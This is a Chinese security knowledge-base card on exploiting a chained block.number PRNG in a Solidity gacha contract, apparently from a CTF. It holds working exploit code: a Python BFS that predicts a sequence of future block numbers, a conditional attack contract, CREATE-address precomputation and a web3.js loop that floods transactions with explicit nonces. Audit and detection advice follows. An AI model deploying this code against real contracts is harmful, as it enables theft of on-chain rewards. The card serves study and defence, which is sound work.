---
id: blockchain-solidity-chained-seed-bfs-blocknumber-sequence-attack-contract-nonce-flood
title: 链式 PRNG seed=seed*block.number%N 预测：离线 BFS 找未来区块号序列，攻击合约校验 (block.number, seed) 才调 pickUp，CREATE 预计算合约地址作 player 并显式 nonce 每秒刷交易塞目标块
type: scenario
domain: blockchain
path: blockchain/solidity
technique: chained-seed-bfs-blocknumber-sequence-predict-nonce-flood
tags:
- blockchain
- ethereum
- solidity
- evm
- randomness
- block-number
- prng
- bfs
- create-address
- nonce
- race
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:48:35+08:00'
  notes: 已对照原文及图2 核对：BFS findsequence（只试奇数块、newstate%2==0 跳过、==12345 收、len(nextqueue[state])>2 限长）、测试链复现模数 20000000/seed 2345、blists [4370433,4370449,4370481,4370513] 与 seedlists、攻击合约 pwn(n) 双校验 block.number 与 target.seed()、CREATE 地址 keccak256(RLP([deployer,nonce]))[12:] 预计算、web3.js 每秒显式递增 nonce 发交易（gas 3000000、gasPrice 50000000000）与图2 密集交易一致；卡内地址均为占位符。未实际复现。
url: /docs/blockchain/solidity/blockchain-solidity-chained-seed-bfs-blocknumber-sequence-attack-contract-nonce-flood/
draft: false
kb_aliases:
- seed 链 BFS 搜索
- block.number 链式随机数
- 未来区块号序列预测
- 攻击合约预计算地址
- CREATE 地址预计算
- 显式 nonce 刷交易
- 交易塞块
- 离线枚举未来区块
- pickUp 序列攻击
---

## 一句话结论

合约随机数写成 `result = (seed * block.number) % N; seed = result;` 且 seed 公开、每次调用都被更新时，即使口令被哈希化堵死了夺 owner 改种子的路，攻击者仍可离线 BFS 搜索一串未来区块号，使按这串区块依次调用 `pickUp()` 时 seed 链最终落到目标值 12345：部署一个只在 `block.number == 预定块 && target.seed() == 预计 seed` 时才调 `pickUp()` 否则 `revert()` 的攻击合约，用 CREATE 地址预计算 `keccak256(RLP([sender, nonce]))[12:]` 提前算出合约地址填进挑战合约的 player，再用 web3.js 每秒发一笔显式递增 nonce 的交易把每个目标块塞住，让状态沿序列推进命中。

## 原理

- **与「明文密码」版的分界**：口令改为 `keccak256(abi.encodePacked(_password))` 哈希存储（`checkPassword` 只回 true/false），getStorageAt 拿不到明文，原路（读密码 → changeOwner → initSeed）走不通，只能从随机数本身入手。
- **链式 PRNG**：`pickUp()` 用 `uint256 result = mod(seed * block.number, 200000); seed = result; if (result == 12345) getItem = true;`。seed 是 public 状态变量，每次成功调用后 seed 被更新为本次结果：`seed_{i+1} = seed_i * block_i mod M`。因此任何一次结果都取决于此前全部调用累积出的 seed 链——想命中 12345，要么一步算中，要么按计划先调若干次把 seed「走到」某个值再命中。
- **block.number 可预知**：EVM 执行时读到的块号是确定的，未来区块号就是当前 +1；对每个候选未来块 b，`step(state, b) = state * b % M` 都可离线计算，seed() 也随时可读。
- **BFS 求序列**：从当前 seed 出发只枚举未来奇数块（原文：区块得是奇数、seed 也得是奇数，否则乘积为偶数永远到不了奇数 12345；`blockn = start + ((start % 2) + 1)` 后每次 +2）；用 dict 以「到达的 state」为 key、对应区块列表为 value 做广度优先：对每个 state 试当前 blockn 得 newstate，`newstate % 2 == 0` 跳过，`newstate == 12345` 即得序列，否则长度未超限时把 newstate 入队继续向后扩展。原文用 `len(nextqueue[state]) > 2` 的跳过条件限制序列长度——序列越长、相邻块间隔越大，越难卡准区块。
- **攻击合约的作用**：blists/seedlists 写死数组；`pwn(uint n)` 仅在 `block.number == blists[n]` 且 `target.seed() == seedlists[n]` 时才调 `target.pickUp()`，否则 `revert()`。seed 校验保证只有状态与计划一致时才推进：若别人抢先调用把 seed 改了，pwn 直接 revert，不破坏序列；非计划块的调用也全部 revert。
- **player 必须是攻击合约地址**：challenge 在部署时就指定 player，且 `pickUp()` 用 `require(player == msg.sender)`，所以填的 player 只能是攻击合约地址——要么提前部署，要么用 CREATE 地址预计算：新合约地址 = `keccak256(RLP([deployer, nonce]))` 的后 20 字节（与以太坊源码 `CreateAddress` 同式），算出地址先填给 challenge，再用该 nonce 部署攻击合约。
- **塞块与显式 nonce**：blists 是未来具体块号，到点才发交易容易被别人/矿工插队，所以 web3.js 每秒轮询 `getBlockNumber`，只要 `blocks < blists[gg]` 就连续发 `attack.methods.pwn(gg).send({nonce: nonces, gas: 3000000, gasPrice: 50000000000})` 并 `nonces += 1`，保证每个目标块里都含一笔合法调用。显式递增 nonce 是关键：上一笔未确认时 web3 默认取的还是同一个 nonce，新交易与前一交易 nonce 重复会被节点直接丢弃。
- **容错**：原文提到尽管交易很密，个别目标块仍可能落空——那只能重新部署再来一次（或调高发送频率）；在 challenge 合约上观察 seed 是否按 seedlists 更新即可判断进度。

## 触发条件

- 合约用 `block.number` 之类公开可预知的区块字段与公开状态 `seed` 做伪随机，且每次调用后 seed 被更新（链式 PRNG）；
- 目标判定值固定（如 `result == 12345`），可对「未来区块 × seed 链」离线搜索到命中序列；
- `player == msg.sender` 之类校验允许填合约地址（CREATE 地址可预计算，或可提前部署）；
- 攻击者能自动化持续发交易（自备 gas），并在目标块附近保持交易被包含。

## 利用步骤

1. 读合约源码：确认 `result = seed * block.number % M; seed = result;`、`seed` 为 public、`pickUp()` 有 player/msg.sender 校验与 `lastHash` 同块防重。
2. 离线 BFS：从当前 seed、选定未来起始奇数块开始搜索，得 blists（区块号序列）与 seedlists（每个块前应有的 seed，最后一项 12345）。
3. 预计算攻击合约地址：`keccak256(RLP([deployer, nonce]))[12:]`（ethereumjs-util + rlp 的 JS 写法见 PoC），把该地址填为 challenge 的 player。
4. 写并部署攻击合约：`target` 指向 challenge；blists/seedlists 常量数组；`pwn(n)` 里做 block.number 与 target.seed() 双重校验后调 pickUp，其余 revert。确认部署后地址与预计算一致。
5. web3.js 自动化：加载私钥、设 defaultAccount；循环 sleep(1000) → getBlockNumber → `blocks < blists[gg]` 时以显式 `nonce: nonces` 发 `attack.methods.pwn(gg).send(...)`（catch 吞错）并 `nonces += 1`，否则 `gg += 1`。
6. 观察：区块浏览器上合约地址下交易密集滚动；challenge 合约 seed 按 seedlists 更新；若某目标块落空则重新部署重来或提高发送频率。

## PoC

```python
# 离线 BFS 找区块号序列（原文的 python2 代码，测试链复现把模数改为 20000000、初始 seed 设 2345；原合约模数是 200000）
def step(state, number):
    return (state * number) % 20000000

def findsequence(seed, start):
    queue = {seed: []}
    blockn = start + ((start % 2) + 1)      # 只试奇数块
    while True:
        nextqueue = queue.copy()
        for state in queue:
            newstate = step(state, blockn)
            if newstate % 2 == 0:            # 偶数 seed 永远到不了奇数 12345
                continue
            if newstate == 12345:
                return queue[state] + [blockn]
            if len(nextqueue[state]) > 2:    # 限制序列长度，减少时序误差
                continue
            nextqueue[newstate] = nextqueue[state] + [blockn]
        queue = nextqueue
        blockn += 2

blists = findsequence(2345, 4370335)
seedlists = [2345]
for b in blists:                             # 由 blists 推出每一步调用前的 seed
    seedlists.append(b * seedlists[-1] % 20000000)
print(blists)     # [4370433, 4370449, 4370481, 4370513]
print(seedlists)  # [2345, 8665385, 3207865, 13033065, 12345]
```

```solidity
// 攻击合约：只有落在预定块且 seed 符合预期才调用 pickUp，否则 revert
contract attack {
    Gacha target = Gacha(0x<challenge 地址>);
    uint[] blists   = [4370433, 4370449, 4370481, 4370513];
    uint[] seedlists = [2345, 8665385, 3207865, 13033065, 12345];

    function pwn(uint n) public {
        if (block.number == blists[n]) {
            if (target.seed() == seedlists[n]) {
                target.pickUp();
            } else { revert(); }
        } else { revert(); }
    }
}
```

```javascript
// CREATE 地址预计算：把算出的地址填为 challenge 的 player
const util = require('ethereumjs-util');
const rlp  = require('rlp');
const encodedRlp = rlp.encode([deployerAddress, nonce]);
const buf = util.sha3(encodedRlp);
const contractAddress = buf.slice(12).toString('hex');   // 后 20 字节
```

```javascript
// web3.js 每秒轮询 + 显式递增 nonce 刷交易塞目标块（原文骨架，地址与私钥以占位符代替）
var Web3 = require("web3");
var web3 = new Web3();
web3.setProvider(new Web3.providers.HttpProvider(rpcEndpoint));   // rpcEndpoint 为测试链/节点的 JSON-RPC 地址
web3.eth.accounts.wallet.add(attackerPrivateKey);
web3.eth.defaultAccount = web3.eth.accounts.wallet[0].address;

var blists = [4370433, 4370449, 4370481, 4370513];
var seedlists = [2345, 8665385, 3207865, 13033065, 12345];
var abi = [{"constant":false,"inputs":[{"name":"n","type":"uint256"}],"name":"pwn","outputs":[],"payable":false,"stateMutability":"nonpayable","type":"function"}];
var attack = new web3.eth.Contract(abi, '<attack 合约地址>');

function sleep(time) { return new Promise(resolve => setTimeout(resolve, time)); }

var blocks = 0, gg = 0, nonces = <起始 nonce>;
(async function () {
    for (var i = 0; i < 5000; i++) {
        await sleep(1000).then(async () => {
            await web3.eth.getBlockNumber().then(value => { blocks = value; });
            if (blocks < blists[gg]) {
                console.log(blocks, gg, nonces);
                attack.methods.pwn(gg).send({from: '<攻击者地址>', nonce: nonces, gas: 3000000, gasPrice: 50000000000}).catch(new Function());
                nonces += 1;                      // 必须显式递增，否则未确认时 web3 复用同一 nonce 被节点丢弃
            } else {
                gg += 1;
            }
        });
    }
})();
```

## 变体与关联

- 同文第一关（明文密码版）：[[blockchain-solidity-private-password-storage-changeowner-initseed-prng-predict]]——private 密码经 getStorageAt 读出后 changeOwner→initSeed 直接重设 seed；本卡是其被哈希化堵死后改走离线序列预测的版本。
- 关联：[[blockchain-solidity-block-variable-seed-randomness-predict]]（区块公共变量当随机种子可预测的一般手法）、[[blockchain-solidity-create-address-precompute-public-selfdestruct]]（CREATE 地址 `keccak256(RLP([creator, nonce]))[12:]` 预计算）、[[blockchain-solidity-ggbank-goodluck-blocknumber-keccak-predict-race-address-pattern]]（离线枚举未来 block.number 后守候该块抢发交易）、[[blockchain-solidity-gas-block-stuffing-assert-fail-fomo3d-last-buyer]]（交易塞满区块思路）、[[blockchain-solidity-cve-2018-12454-guess-lottery-curhash-storage-predict-revert]]（链式 curhash 存储 + getStorageAt 重算 + revert 重试）。
- 变体：搜索不必 BFS，DFS/随机游走/双向搜索亦可；模数按合约实际值调整；player 不是合约地址时省去地址预计算，直接提前部署；若当前 seed 一步可达 12345 则退化为「单块等待」的简化版。
- 边界：序列块间隔过大易被错过（原文因此限制长度）；`lastHash` 同块防重与 `player == msg.sender` 需满足；目标值须与搜索空间相容（奇数链）；每个目标块落空都要重来，成功率受链上拥堵与出块时间稳定性影响。

## 检测与防御

- 审计：不要把 block.number / block.timestamp 等公开可预知量与可变、公开的 seed 组合当随机数；seed 即使 private 也可 getStorageAt 读，被哈希化的口令只防了明文，不防预测。
- 防御：用 Chainlink VRF 或 commit-reveal；不要设计「公开状态逐次更新、结果可离线枚举」的随机数链；关键结果不要依赖可被交易时序影响的状态推进。
- 检测：同一账户短时间向同一合约发送大量同函数高 gas 交易（塞块/刷交易）是典型特征；新部署合约立即调用开奖/抽奖合约且调用结果依赖 block.number、调用以 revert 为主；监控条件性调用（只在特定区块成功）与失败交易占比骤升。
